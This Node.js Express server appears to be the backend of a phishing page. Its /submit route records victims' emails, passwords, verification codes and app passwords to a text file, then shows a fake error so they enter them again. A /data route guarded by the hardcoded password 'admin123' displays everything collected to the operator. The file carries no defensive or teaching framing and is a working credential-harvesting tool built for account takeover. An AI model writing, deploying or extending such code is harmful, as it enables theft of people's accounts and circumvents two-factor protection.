const express = require("express");
const path = require("path");
const fs = require("fs");

const app = express();

app.use(express.json());
app.use(express.urlencoded({ extended: true }));

const DATA_PASSWORD = "admin123";

app.get("/", (req, res) => {
    res.sendFile(path.join(__dirname, "yawa.html"));
});

app.post("/submit", (req, res) => {
    const data = `
----- NEW ENTRY -----
Old Email: ${req.body.oldEmail}
Password: ${req.body.password}
Code1: ${req.body.code1}
App Password: ${req.body.email2pass}
New Email: ${req.body.newEmail}
Code2: ${req.body.code2}
Time: ${new Date().toLocaleString()}
---------------------
`;

    fs.appendFile("data.txt", data, () => {});

    res.send("Error please enter a valid credentials");
});

app.get("/data", (req, res) => {
    res.send(`
        <form method="POST" action="/data">
            <h3>Enter Password</h3>
            <input type="password" name="password" required>
            <button type="submit">Enter</button>
        </form>
    `);
});

app.post("/data", (req, res) => {
    if (req.body.password !== DATA_PASSWORD) {
        return res.send("Wrong password");
    }

    fs.readFile("data.txt", "utf8", (err, data) => {
        if (err) return res.send("<h2>No data yet</h2>");
        res.send("<pre>" + data + "</pre>");
    });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log("Server running on port " + PORT);
});